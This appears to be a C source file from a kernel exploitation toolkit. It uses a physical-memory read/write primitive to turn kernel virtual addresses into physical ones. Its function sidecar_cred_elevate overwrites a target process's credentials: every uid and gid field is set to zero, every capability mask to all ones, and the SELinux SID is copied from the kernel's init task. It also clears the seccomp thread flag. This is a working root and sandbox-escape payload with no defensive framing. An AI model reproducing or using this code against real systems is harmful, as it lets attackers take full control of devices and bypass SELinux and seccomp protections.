/* SPDX-License-Identifier: GPL-2.0-only */
#include "resident.h"

#define LINEAR_MAP_WINDOW 0x0000800000000000ull

int sidecar_kva_to_phys(const struct sidecar_sa_context *ctx, uint64_t kva, uint64_t *pa_out) {
    if (!ctx || !pa_out)
        return SIDECAR_ERR_INVALID;
    if (kva < ctx->page_offset)
        return SIDECAR_ERR_FAULT;
    uint64_t offset = kva - ctx->page_offset;
    if (offset >= LINEAR_MAP_WINDOW)
        return SIDECAR_ERR_FAULT;
    uint64_t phys = ctx->runtime_memstart_addr + offset;
    if (phys < offset || phys >= (1ull << 48))
        return SIDECAR_ERR_FAULT;
    *pa_out = phys;
    return SIDECAR_OK;
}

int sidecar_kva_to_phys_any(const struct sidecar_sa_context *ctx, uint64_t kva,
                            uint64_t *pa_out) {
    if (!ctx || !pa_out)
        return SIDECAR_ERR_INVALID;
    if (sidecar_kva_to_phys(ctx, kva, pa_out) == SIDECAR_OK)
        return SIDECAR_OK;
    if (kva >= ctx->runtime_text_va) {
        uint64_t offset = kva - ctx->runtime_text_va;
        if (offset < ctx->anchors.image_size) {
            *pa_out = ctx->kernel_phys_base + offset;
            return SIDECAR_OK;
        }
    }
    return SIDECAR_ERR_FAULT;
}

static int guarded_write32(uint64_t pa, uint32_t value) {
    return sidecar_guarded_write32(pa, value) == 0 ? SIDECAR_OK : SIDECAR_ERR_FAULT;
}

static int guarded_write64(uint64_t pa, uint64_t value) {
    return sidecar_guarded_write64(pa, value) == 0 ? SIDECAR_OK : SIDECAR_ERR_FAULT;
}

int sidecar_cred_elevate(const struct sidecar_sa_context *ctx, uint64_t task_phys) {
    if (!ctx || !ctx->profile_ready)
        return SIDECAR_ERR_NO_PROFILE;
    const struct sidecar_kernel_profile *p = &ctx->profile;
    if (p->selinux_sid == SIDECAR_OFFSET_NONE || p->selinux_sid >= 256u)
        return SIDECAR_ERR_INVALID;

    uint64_t cred_va = sidecar_phys_read64(task_phys + p->task_cred);
    uint64_t cred_pa = 0;
    if (sidecar_kva_to_phys(ctx, cred_va, &cred_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;
    if (sidecar_phys_read32(cred_pa + p->cred_usage) != 1u)
        return SIDECAR_ERR_USAGE;

    uint64_t init_cred_va = sidecar_phys_read64(ctx->init_task_phys + p->task_cred);
    uint64_t init_cred_pa = 0;
    if (sidecar_kva_to_phys(ctx, init_cred_va, &init_cred_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;
    uint64_t init_security_va = sidecar_phys_read64(init_cred_pa + p->cred_security);
    uint64_t init_security_pa = 0;
    if (sidecar_kva_to_phys(ctx, init_security_va, &init_security_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;
    uint32_t kernel_sid = sidecar_phys_read32(init_security_pa + p->selinux_sid);

    uint64_t security_va = sidecar_phys_read64(cred_pa + p->cred_security);
    uint64_t security_pa = 0;
    if (sidecar_kva_to_phys(ctx, security_va, &security_pa) != SIDECAR_OK)
        return SIDECAR_ERR_FAULT;

    const uint16_t uid_offsets[] = {
        p->cred_uid,  p->cred_gid, p->cred_suid, p->cred_sgid, p->cred_euid,
        p->cred_egid, p->cred_fsuid, p->cred_fsgid,
    };
    for (size_t i = 0; i < sizeof(uid_offsets) / sizeof(uid_offsets[0]); i++) {
        if (uid_offsets[i] == SIDECAR_OFFSET_NONE)
            return SIDECAR_ERR_INVALID;
        int rc = guarded_write32(cred_pa + uid_offsets[i], 0);
        if (rc != SIDECAR_OK)
            return rc;
    }
    const uint16_t cap_offsets[] = {
        p->cred_cap_inheritable, p->cred_cap_permitted, p->cred_cap_effective,
        p->cred_cap_bset,        p->cred_cap_ambient,
    };
    for (size_t i = 0; i < sizeof(cap_offsets) / sizeof(cap_offsets[0]); i++) {
        if (cap_offsets[i] == SIDECAR_OFFSET_NONE)
            return SIDECAR_ERR_INVALID;
        int rc = guarded_write64(cred_pa + cap_offsets[i], ~0ull);
        if (rc != SIDECAR_OK)
            return rc;
    }
    int rc = guarded_write32(security_pa + p->selinux_sid, kernel_sid);
    if (rc != SIDECAR_OK)
        return rc;

    if (p->task_thread_info_flags != SIDECAR_OFFSET_NONE) {
        uint64_t flags_pa = task_phys + p->task_thread_info_flags;
        uint64_t flags = sidecar_phys_read64(flags_pa);
        flags &= ~(1ull << SIDECAR_TIF_SECCOMP_BIT);
        rc = guarded_write64(flags_pa, flags);
        if (rc != SIDECAR_OK)
            return rc;
    }
    return SIDECAR_OK;
}
